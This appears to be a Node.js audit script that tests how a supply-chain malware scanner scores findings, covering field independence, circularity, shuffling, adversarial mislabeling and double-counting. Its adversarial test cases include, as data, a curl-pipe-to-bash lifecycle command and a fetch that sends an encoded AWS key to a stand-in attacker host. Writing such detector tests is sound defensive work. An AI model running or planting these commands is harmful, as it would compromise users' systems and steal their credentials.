'use strict';

/**
 * QW-0.5b — Evidence Integrity Audit
 *
 * Tests:
 * 1. Field independence audit (each field vs severity/detector)
 * 2. Circularity test (remove field, recalculate, see what remains)
 * 3. Shuffle test (alter one field, measure impact on score)
 * 4. Adversarial mislabeling test (high severity + weak evidence, etc.)
 * 5. Double-count rate (same signal counted multiple times)
 *
 * Usage: node qw0.5b-evidence-integrity.cjs
 */

const fs = require('fs');
const path = require('path');

// ── Load engine dependencies ──────────────────────────────────────────────
const cloud = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'index.js'));
const { buildCorpus } = require(path.resolve(__dirname, 'pr-corpus.cjs'));

// ── ScoringEngine (same as QW-0.5) ───────────────────────────────────────
const CONFIG = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'scanner', 'config.js'));
const RiskConcentrator = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'risk', 'concentration.js'));
const BayesianEngine = require(path.resolve(__dirname, '..', '..', '..', 'packages', 'worker', 'core', 'evidence', 'bayesian_engine.js'));

class RealScoringEngine {
    constructor() {
        this.config = CONFIG.SCORING;
        this.weights = this.config.CONTEXT_WEIGHTS;
    }
    computeRankScore(f) {
        let intentCfg = { ...(CONFIG.SCORING.INTENT_MATRIX[f.intent] || { baseSeverity: 0.5, weight: 1.0 }) };
        const isHardNegative = this._isHardNegative(f._fullPath || f._file || f.file || '');
        if (isHardNegative) intentCfg.weight *= 0.5;
        const confidence = BayesianEngine.calculatePosterior([f], {
            isHardNegative, isNewFile: f.isNewInDiff, isRootUtility: this._isRootUtility(f._fullPath || f.file || f.file || '')
        });
        const severity = (f.riskLevel || f.severity || (intentCfg.baseSeverity * 10)) / 10;
        const exploitability = Math.max(0, Math.min(1, f.exploitability || 0.5));
        const contextWeight = this.getContextWeight(f._fullPath || f._file || f.file || '');
        const provenanceWeight = this.provenanceScore(f.provenance || 'HISTORICAL');
        const chainBonus = this.chainBonusScore(f.chainTags || [], f.signals || []);
        const benignityDiscount = this.benignityDiscountScore(f.provenance || 'HISTORICAL', f._fullPath || f._file || f.file || '');
        const base = 0.20 * severity + 0.35 * confidence + 0.15 * exploitability + 0.10 * provenanceWeight + 0.15 * chainBonus + 0.05 * (f.isNewInDiff ? 1.0 : 0.0);
        let adjusted = base * contextWeight * intentCfg.weight * (1 - benignityDiscount);
        const filePath = (f._fullPath || f.file || '').toLowerCase();
        if (filePath.includes('postinstall') || filePath.includes('preinstall') || filePath.includes('install.js')) adjusted *= 2.7;
        return Math.max(0, Math.min(1, adjusted)) * 100;
    }
    _isRootUtility(file) { const parts = file.replace(/\\/g, '/').split('/'); const filename = parts[parts.length - 1]; return ['utils.js', 'helpers.js', 'index.js'].includes(filename) && parts.length < 5; }
    provenanceScore(prov) { const w = { 'SANDBOX_CONFIRMATION': 1.0, 'RUNTIME_TELEMETRY': 0.9, 'DIFF_NEW': 0.8, 'PRODUCTION_FILE': 0.7, 'BENIGN_NOISE': 0.3, 'HISTORICAL': 0.5 }; return w[prov] || 0.5; }
    _isHardNegative(file) { const n = file.toLowerCase().replace(/\\/g, '/'); return ['webpack', 'babel', 'vite', 'compiler', 'minify', 'rollup', 'esbuild', 'parcel', 'eslint', 'prettier', 'postcss', 'autoprefixer', 'terser', 'uglify'].some(p => n.includes(p)); }
    getContextWeight(fullPath) { const parts = fullPath.split(/[\\/]/); const filename = parts[parts.length - 1]; if (this.weights[filename]) return this.weights[filename]; for (const dir in this.weights) { if (parts.includes(dir)) return this.weights[dir]; } return this.weights['default'] || 0.7; }
    benignityDiscountScore(provenance, file) { const n = file.toLowerCase().replace(/\\/g, '/'); if (n.includes('postinstall') || n.includes('preinstall') || n.includes('install.js')) return 0; let d = 0; if (provenance === 'TEST_FIXTURE') d += 0.60; if (provenance === 'DOC_EXAMPLE') d += 0.50; if (provenance === 'GENERATED') d += 0.65; if (provenance === 'BENIGN_NOISE') d += 0.70; if (n.includes('/node_modules/')) d += 0.90; if (n.includes('/dist/')) d += 0.85; if (n.includes('/build/')) d += 0.80; if (n.includes('/vendor/')) d += 0.85; if (n.includes('/fixtures/')) d += 0.75; if (n.includes('/__tests__/')) d += 0.75; if (n.includes('/test/')) d += 0.60; if (n.includes('/docs/')) d += 0.55; if (n.includes('/examples/')) d += 0.50; if (n.includes('/lib/')) d += 0.25; if (n.includes('/adapters/')) d += 0.15; if (n.includes('/core/')) d += 0.15; if (n.includes('/helpers/')) d += 0.15; if (n.includes('/utils/')) d += 0.15; if (n.includes('/scripts/')) d += 0.20; if (n.includes('.d.ts')) d += 0.45; return Math.max(0, Math.min(1, d)); }
    chainBonusScore(tags = [], signals = []) { let bonus = 0; if (tags.includes('EXECUTION') && tags.includes('EXFILTRATION')) bonus += 0.15; if (signals.length > 3) bonus += 0.05; return Math.min(0.20, bonus); }
    calculateFileRisk(findings, fullPath) { if (!findings || findings.length === 0) return 0; const unique = new Map(); findings.forEach(f => { const key = `${f.type}:${f.line}`; if (!unique.has(key) || f.severity > unique.get(key).severity) unique.set(key, f); }); const ranks = Array.from(unique.values()).map(f => this.computeRankScore({ ...f, file: fullPath, _fullPath: fullPath })); return Math.max(...ranks) / 100; }
    calculateGlobalScore(fileRisks, mode = 'REPO') { const valid = (fileRisks || []).filter(r => !isNaN(r)); if (valid.length === 0) return 0; const stats = RiskConcentrator.analyze(valid); const anchorRisk = stats.top1; const top3Risk = stats.top3; const concentration = stats.concentration; const avgRisk = valid.reduce((s, v) => s + v, 0) / valid.length; const w = { anchor: 0.40, top3: 0.25, concentration: 0.20, noiseDampening: 0.15 }; const gamma = 0.25; const globalRaw = w.anchor * anchorRisk + w.top3 * top3Risk + w.concentration * concentration + w.noiseDampening * (avgRisk * gamma); const lambda = mode === 'PR' ? 2.5 : mode === 'REPO' ? 2.2 : 2.3; return Math.max(0, Math.min(1, 1 - Math.exp(-lambda * globalRaw))); }
}

// ── Enrichment functions (same as index.js) ──────────────────────────────
function deriveConfidence(alert) {
    const sev = alert.riskLevel || alert.severity || 5;
    if (sev >= 9) return 0.95;
    if (sev >= 7) return 0.85;
    if (sev >= 5) return 0.70;
    if (sev >= 3) return 0.55;
    return 0.40;
}
function deriveChainTags(alert) {
    const tags = [];
    const type = (alert.type || '').toUpperCase();
    if (type.includes('EXEC') || type.includes('PROCESS') || type.includes('SPAWN') || type.includes('SHELL')) tags.push('EXECUTION');
    if (type.includes('NETWORK') || type.includes('FETCH') || type.includes('HTTP') || type.includes('EXFIL')) tags.push('EXFILTRATION');
    if (type.includes('SECRET') || type.includes('KEY') || type.includes('ENV') || type.includes('TOKEN')) tags.push('SECRET');
    if (type.includes('OBFUSC') || type.includes('ENTROPY') || type.includes('BASE64') || type.includes('EVASION')) tags.push('OBFUSCATION');
    if (type.includes('LIFECYCLE') || type.includes('INSTALL') || type.includes('DEPENDENCY')) tags.push('SUPPLY_CHAIN');
    if (type.includes('PERSIST') || type.includes('FS') || type.includes('WRITE')) tags.push('PERSISTENCE');
    if (type.includes('COORDINATED') || type.includes('EXFIL')) tags.push('EXFILTRATION');
    if (type.includes('C2') || type.includes('KNOWN_C2')) tags.push('EXECUTION', 'EXFILTRATION');
    return tags;
}
function deriveSignals(alert) {
    if (alert.type === 'CAPABILITY_CHAIN' && Array.isArray(alert.evidence)) return alert.evidence.filter(e => typeof e === 'string' && !e.startsWith('['));
    if (alert.line) return [alert.line.substring(0, 100)];
    if (alert.script) return [alert.script];
    if (alert.evidence && typeof alert.evidence === 'string') return alert.evidence.split('\n').filter(Boolean).slice(0, 3);
    return [];
}
function deriveExploitability(alert) {
    const sev = alert.riskLevel || alert.severity || 5;
    const type = (alert.type || '').toUpperCase();
    if (type.includes('COORDINATED') || type.includes('C2') || type.includes('KNOWN_C2')) return 0.95;
    if (type.includes('EXEC') && type.includes('SECRET')) return 0.90;
    if (sev >= 9) return 0.85;
    if (sev >= 7) return 0.70;
    if (sev >= 5) return 0.55;
    return 0.40;
}
function enrichAlert(alert, filename, opts = {}) {
    return {
        ...alert, _file: filename, _fullPath: opts.fullPath || filename,
        intent: alert.intent || 'POLICY_VIOLATION',
        confidence: deriveConfidence(alert), chainTags: deriveChainTags(alert),
        signals: deriveSignals(alert), severity: typeof alert.riskLevel === 'number' ? alert.riskLevel : 5,
        provenance: opts.provenance || 'UNKNOWN', isNewInDiff: opts.isNewInDiff || false,
        exploitability: deriveExploitability(alert),
    };
}

// ── 1. FIELD INDEPENDENCE AUDIT ──────────────────────────────────────────
function auditFieldIndependence(findings) {
    const audit = [];
    for (const f of findings) {
        const sev = f.severity || f.riskLevel || 5;
        const type = f.type || '';
        
        // Check: confidence is derived from severity
        const confFromSev = deriveConfidence({ riskLevel: sev });
        const confFromType = deriveConfidence({ riskLevel: 5, type }); // same type, different severity
        const confIndependent = Math.abs(confFromSev - confFromType) > 0.01;
        
        // Check: chainTags are derived from type name
        const tagsFromType = deriveChainTags({ type });
        const tagsFromContent = deriveChainTags({ type: 'UNRELATED', evidence: f.evidence });
        const tagsIndependent = JSON.stringify(tagsFromType) !== JSON.stringify(tagsFromContent);
        
        // Check: exploitability is derived from severity/type
        const explFromSev = deriveExploitability({ riskLevel: sev });
        const explFromType = deriveExploitability({ riskLevel: 5, type });
        const explIndependent = Math.abs(explFromSev - explFromType) > 0.01;
        
        audit.push({
            type, severity: sev,
            confidence: { value: f.confidence, fromSeverity: confFromSev, independent: confIndependent },
            chainTags: { value: f.chainTags, fromType: tagsFromType, independent: tagsIndependent },
            exploitability: { value: f.exploitability, fromSeverity: explFromSev, independent: explIndependent },
        });
    }
    return audit;
}

// ── 2. CIRCULARITY TEST ──────────────────────────────────────────────────
function testCircularity(findings, engine) {
    const results = [];
    for (const f of findings.slice(0, 20)) { // sample 20
        const base = engine.computeRankScore(f);
        
        // Remove severity
        const noSev = { ...f, severity: 5, riskLevel: 5 };
        const scoreNoSev = engine.computeRankScore(noSev);
        
        // Remove type
        const noType = { ...f, type: 'UNKNOWN', chainTags: [], signals: [] };
        const scoreNoType = engine.computeRankScore(noType);
        
        // Remove confidence
        const noConf = { ...f, confidence: 0.5 };
        const scoreNoConf = engine.computeRankScore(noConf);
        
        // Remove chainTags
        const noChain = { ...f, chainTags: [], signals: [] };
        const scoreNoChain = engine.computeRankScore(noChain);
        
        // Remove provenance
        const noProv = { ...f, provenance: 'HISTORICAL' };
        const scoreNoProv = engine.computeRankScore(noProv);
        
        // Remove exploitability
        const noExpl = { ...f, exploitability: 0.5 };
        const scoreNoExpl = engine.computeRankScore(noExpl);
        
        results.push({
            type: f.type, severity: f.severity,
            base: base.toFixed(1),
            noSeverity: scoreNoSev.toFixed(1),
            noType: scoreNoType.toFixed(1),
            noConfidence: scoreNoConf.toFixed(1),
            noChainTags: scoreNoChain.toFixed(1),
            noProvenance: scoreNoProv.toFixed(1),
            noExploitability: scoreNoExpl.toFixed(1),
            severityImpact: (base - scoreNoSev).toFixed(1),
            typeImpact: (base - scoreNoType).toFixed(1),
            confidenceImpact: (base - scoreNoConf).toFixed(1),
            chainImpact: (base - scoreNoChain).toFixed(1),
            provenanceImpact: (base - scoreNoProv).toFixed(1),
            exploitabilityImpact: (base - scoreNoExpl).toFixed(1),
        });
    }
    return results;
}

// ── 3. SHUFFLE TEST ──────────────────────────────────────────────────────
function testShuffle(findings, engine) {
    const results = [];
    for (const f of findings.slice(0, 20)) {
        const base = engine.computeRankScore(f);
        
        // Shuffle severity (10→2, 2→10)
        const shuffledSev = { ...f, severity: f.severity >= 7 ? 2 : 9, riskLevel: f.severity >= 7 ? 2 : 9 };
        const scoreShuffledSev = engine.computeRankScore(shuffledSev);
        
        // Shuffle type (swap with unrelated)
        const shuffledType = { ...f, type: f.type === 'CAPABILITY_CHAIN' ? 'SEMANTIC_SECRET_ACCESS' : 'CAPABILITY_CHAIN' };
        const scoreShuffledType = engine.computeRankScore(shuffledType);
        
        // Shuffle filename (src→docs)
        const shuffledFile = { ...f, _file: 'docs/example.js', _fullPath: 'docs/example.js' };
        const scoreShuffledFile = engine.computeRankScore(shuffledFile);
        
        // Shuffle provenance (DIFF_NEW→HISTORICAL)
        const shuffledProv = { ...f, provenance: 'HISTORICAL' };
        const scoreShuffledProv = engine.computeRankScore(shuffledProv);
        
        results.push({
            type: f.type, severity: f.severity,
            base: base.toFixed(1),
            sevShuffled: scoreShuffledSev.toFixed(1),
            typeShuffled: scoreShuffledType.toFixed(1),
            fileShuffled: scoreShuffledFile.toFixed(1),
            provShuffled: scoreShuffledProv.toFixed(1),
            sevDelta: (scoreShuffledSev - base).toFixed(1),
            typeDelta: (scoreShuffledType - base).toFixed(1),
            fileDelta: (scoreShuffledFile - base).toFixed(1),
            provDelta: (scoreShuffledProv - base).toFixed(1),
        });
    }
    return results;
}

// ── 4. ADVERSARIAL MISLABELING TEST ──────────────────────────────────────
function testAdversarialMislabeling(engine) {
    const cases = [
        {
            name: 'Case A: High severity + weak evidence',
            finding: { type: 'LOW_RISK_PATTERN', severity: 10, riskLevel: 10, intent: 'POLICY_VIOLATION', _file: 'test.js', _fullPath: 'test.js', confidence: 0.95, chainTags: [], signals: [], provenance: 'DIFF_NEW', isNewInDiff: true, exploitability: 0.85 },
            expected: { shouldNotBlock: true, reason: 'severity=10 but no malicious capability' }
        },
        {
            name: 'Case B: Medium severity + strong evidence chain',
            finding: { type: 'COORDINATED_NETWORK_EXFIL', severity: 5, riskLevel: 5, intent: 'EXFILTRATION', _file: 'src/malware.js', _fullPath: 'src/malware.js', confidence: 0.70, chainTags: ['SECRET', 'EXECUTION', 'EXFILTRATION'], signals: ['process.env', 'Buffer.from', 'fetch'], provenance: 'DIFF_NEW', isNewInDiff: true, exploitability: 0.55 },
            expected: { shouldElevate: true, reason: '3 chain tags + EXFILTRATION intent' }
        },
        {
            name: 'Case C: Dangerous capability + benign usage',
            finding: { type: 'CAPABILITY_CHAIN', severity: 8, riskLevel: 8, intent: 'EXECUTION', _file: 'node_modules/uptime-check/index.js', _fullPath: 'node_modules/uptime-check/index.js', confidence: 0.85, chainTags: ['EXECUTION'], signals: ['child_process.exec'], provenance: 'HISTORICAL', isNewInDiff: false, exploitability: 0.70 },
            expected: { shouldNotBlock: true, reason: 'node_modules + HISTORICAL = benign context' }
        },
        {
            name: 'Case D: Three small correlated signals',
            finding: { type: 'COORDINATED_NETWORK_EXFIL', severity: 7, riskLevel: 7, intent: 'EXFILTRATION', _file: 'src/exfil.js', _fullPath: 'src/exfil.js', confidence: 0.85, chainTags: ['SECRET', 'EXECUTION', 'EXFILTRATION'], signals: ['process.env.AWS_KEY', 'Buffer.from(key).toString("hex")', 'fetch("http://evil.xyz/" + b64)'], provenance: 'DIFF_NEW', isNewInDiff: true, exploitability: 0.70 },
            expected: { shouldBlock: true, reason: 'SECRET + EXECUTION + EXFILTRATION chain' }
        },
        {
            name: 'Case E: Lifecycle script in package.json',
            finding: { type: 'MALICIOUS_LIFECYCLE_SCRIPT', severity: 9, riskLevel: 9, intent: 'SUPPLY_CHAIN_TAMPERING', _file: 'package.json', _fullPath: 'package.json', confidence: 0.95, chainTags: ['SUPPLY_CHAIN'], signals: ['curl http://evil.xyz/malware.sh | bash'], provenance: 'DIFF_NEW', isNewInDiff: true, exploitability: 0.85 },
            expected: { shouldBlock: true, reason: 'lifecycle + dangerous command + 2.7x multiplier' }
        },
        {
            name: 'Case F: Benign postinstall (npm rebuild)',
            finding: { type: 'SUSPICIOUS_LIFECYCLE_SCRIPT', severity: 5, riskLevel: 5, intent: 'SUPPLY_CHAIN_TAMPERING', _file: 'package.json', _fullPath: 'package.json', confidence: 0.70, chainTags: ['SUPPLY_CHAIN'], signals: ['npm rebuild'], provenance: 'HISTORICAL', isNewInDiff: false, exploitability: 0.40 },
            expected: { shouldNotBlock: true, reason: 'benign lifecycle + HISTORICAL + no dangerous commands' }
        },
    ];
    
    const results = [];
    for (const c of cases) {
        const score = engine.computeRankScore(c.finding);
        const verdict = score >= 80 ? 'BLOCK' : score >= 55 ? 'REVIEW' : 'PASS';
        results.push({
            name: c.name,
            score: score.toFixed(1),
            verdict,
            expected: c.expected,
            passed: (c.expected.shouldBlock && verdict === 'BLOCK') ||
                    (c.expected.shouldNotBlock && verdict !== 'BLOCK') ||
                    (c.expected.shouldElevate && score > 60),
        });
    }
    return results;
}

// ── 5. DOUBLE-COUNT RATE ─────────────────────────────────────────────────
function measureDoubleCount(findings, engine) {
    let doubleCounted = 0;
    let total = 0;
    const details = [];
    
    for (const f of findings) {
        total++;
        const sev = f.severity || f.riskLevel || 5;
        
        // Count how many dimensions use severity
        const sevDimensions = [];
        if (sev >= 7) sevDimensions.push('confidence (0.85+)');
        if (sev >= 9) sevDimensions.push('exploitability (0.85)');
        if (sev >= 9) sevDimensions.push('confidence (0.95)');
        
        // Count how many dimensions use type
        const typeDimensions = [];
        const tags = deriveChainTags(f);
        if (tags.length > 0) typeDimensions.push(`chainTags (${tags.join('+')})`);
        if (f.intent) typeDimensions.push(`intent (${f.intent})`);
        
        const isDoubleCounted = sevDimensions.length >= 2;
        if (isDoubleCounted) doubleCounted++;
        
        details.push({
            type: f.type, severity: sev,
            sevDimensions, typeDimensions,
            isDoubleCounted,
        });
    }
    
    return { total, doubleCounted, rate: total > 0 ? doubleCounted / total : 0, details: details.slice(0, 20) };
}

// ── MAIN ─────────────────────────────────────────────────────────────────
async function main() {
    const prs = buildCorpus();
    const malicious = prs.filter(p => p.label === 'malicious');
    const benign = prs.filter(p => p.label === 'benign');
    console.log(`QW-0.5b Evidence Integrity Audit: ${prs.length} PRs\n`);

    // Scan all PRs with enrichment
    console.log('Scanning all PRs...');
    const allFindings = [];
    for (let i = 0; i < prs.length; i++) {
        const p = prs[i];
        for (const f of p.files) {
            const scan = await cloud.scanFile(f.name, f.content, null, { 
                mode: 'local', enrichFindings: true, provenance: 'DIFF_NEW', isNewInDiff: true 
            });
            const alerts = scan.rawAlerts || scan.alerts || [];
            allFindings.push(...alerts.map(a => ({ ...a, _prLabel: p.label, _prSeverity: p.severity })));
        }
        if ((i + 1) % 25 === 0) console.log(`  ${i + 1}/${prs.length}`);
    }
    console.log(`  total findings: ${allFindings.length}\n`);

    const engine = new RealScoringEngine();

    // ── 1. Field Independence ──
    console.log('=== 1. FIELD INDEPENDENCE AUDIT ===');
    const independence = auditFieldIndependence(allFindings);
    const confIndependent = independence.filter(i => i.confidence.independent).length;
    const chainIndependent = independence.filter(i => i.chainTags.independent).length;
    const explIndependent = independence.filter(i => i.exploitability.independent).length;
    console.log(`  confidence independent of severity: ${confIndependent}/${independence.length} (${(confIndependent/independence.length*100).toFixed(1)}%)`);
    console.log(`  chainTags independent of type name: ${chainIndependent}/${independence.length} (${(chainIndependent/independence.length*100).toFixed(1)}%)`);
    console.log(`  exploitability independent of severity/type: ${explIndependent}/${independence.length} (${(explIndependent/independence.length*100).toFixed(1)}%)`);

    // ── 2. Circularity Test ──
    console.log('\n=== 2. CIRCULARITY TEST ===');
    const circular = testCircularity(allFindings, engine);
    const avgSevImpact = circular.reduce((s, c) => s + parseFloat(c.severityImpact), 0) / circular.length;
    const avgTypeImpact = circular.reduce((s, c) => s + parseFloat(c.typeImpact), 0) / circular.length;
    const avgConfImpact = circular.reduce((s, c) => s + parseFloat(c.confidenceImpact), 0) / circular.length;
    const avgChainImpact = circular.reduce((s, c) => s + parseFloat(c.chainImpact), 0) / circular.length;
    const avgProvImpact = circular.reduce((s, c) => s + parseFloat(c.provenanceImpact), 0) / circular.length;
    const avgExplImpact = circular.reduce((s, c) => s + parseFloat(c.exploitabilityImpact), 0) / circular.length;
    console.log('  Avg score impact when removing each field:');
    console.log(`    severity:     ${avgSevImpact.toFixed(1)} pts`);
    console.log(`    type:         ${avgTypeImpact.toFixed(1)} pts`);
    console.log(`    confidence:   ${avgConfImpact.toFixed(1)} pts`);
    console.log(`    chainTags:    ${avgChainImpact.toFixed(1)} pts`);
    console.log(`    provenance:   ${avgProvImpact.toFixed(1)} pts`);
    console.log(`    exploitability: ${avgExplImpact.toFixed(1)} pts`);
    console.log('\n  Sample circularity details:');
    circular.slice(0, 5).forEach(c => {
        console.log(`    ${c.type} (sev=${c.severity}): base=${c.base} | -sev=${c.noSeverity}(-${c.severityImpact}) | -type=${c.noType}(-${c.typeImpact}) | -conf=${c.noConfidence}(-${c.confidenceImpact}) | -chain=${c.noChainTags}(-${c.chainImpact})`);
    });

    // ── 3. Shuffle Test ──
    console.log('\n=== 3. SHUFFLE TEST ===');
    const shuffle = testShuffle(allFindings, engine);
    const avgSevDelta = shuffle.reduce((s, c) => s + parseFloat(c.sevDelta), 0) / shuffle.length;
    const avgTypeDelta = shuffle.reduce((s, c) => s + parseFloat(c.typeDelta), 0) / shuffle.length;
    const avgFileDelta = shuffle.reduce((s, c) => s + parseFloat(c.fileDelta), 0) / shuffle.length;
    const avgProvDelta = shuffle.reduce((s, c) => s + parseFloat(c.provDelta), 0) / shuffle.length;
    console.log('  Avg score delta when shuffling each field:');
    console.log(`    severity:     ${avgSevDelta.toFixed(1)} pts`);
    console.log(`    type:         ${avgTypeDelta.toFixed(1)} pts`);
    console.log(`    filename:     ${avgFileDelta.toFixed(1)} pts`);
    console.log(`    provenance:   ${avgProvDelta.toFixed(1)} pts`);

    // ── 4. Adversarial Mislabeling ──
    console.log('\n=== 4. ADVERSARIAL MISLABELING TEST ===');
    const adversarial = testAdversarialMislabeling(engine);
    adversarial.forEach(a => {
        console.log(`  ${a.name}: score=${a.score} verdict=${a.verdict} ${a.passed ? 'PASS' : 'FAIL'}`);
        console.log(`    expected: ${a.expected.reason}`);
    });
    const adversarialPassed = adversarial.filter(a => a.passed).length;
    console.log(`  ${adversarialPassed}/${adversarial.length} adversarial cases passed`);

    // ── 5. Double-Count Rate ──
    console.log('\n=== 5. DOUBLE-COUNT RATE ===');
    const dc = measureDoubleCount(allFindings, engine);
    console.log(`  Total findings: ${dc.total}`);
    console.log(`  Double-counted: ${dc.doubleCounted}`);
    console.log(`  Rate: ${(dc.rate * 100).toFixed(1)}%`);
    console.log('  Sample double-count details:');
    dc.details.filter(d => d.isDoubleCounted).slice(0, 5).forEach(d => {
        console.log(`    ${d.type} (sev=${d.severity}): ${d.sevDimensions.join(', ')}`);
    });

    // ── Write results ──
    const result = {
        experiment: 'QW-0.5b Evidence Integrity Audit',
        date: new Date().toISOString(),
        corpus: { total: prs.length, malicious: malicious.length, benign: benign.length, findings: allFindings.length },
        independence: { confIndependent, chainIndependent, explIndependent, total: independence.length },
        circularity: { avgSevImpact, avgTypeImpact, avgConfImpact, avgChainImpact, avgProvImpact, avgExplImpact, details: circular },
        shuffle: { avgSevDelta, avgTypeDelta, avgFileDelta, avgProvDelta, details: shuffle },
        adversarial: { passed: adversarialPassed, total: adversarial.length, details: adversarial },
        doubleCount: { total: dc.total, doubleCounted: dc.doubleCounted, rate: dc.rate, details: dc.details },
    };

    const outDir = path.resolve(__dirname, '..', 'results');
    if (!fs.existsSync(outDir)) fs.mkdirSync(outDir, { recursive: true });
    const outFile = path.resolve(outDir, `qw0.5b-evidence-integrity-${new Date().toISOString().replace(/[:.]/g, '-')}.json`);
    fs.writeFileSync(outFile, JSON.stringify(result, null, 2));
    console.log(`\nwrote ${outFile}`);
}

main().catch(e => { console.error(e); process.exit(1); });
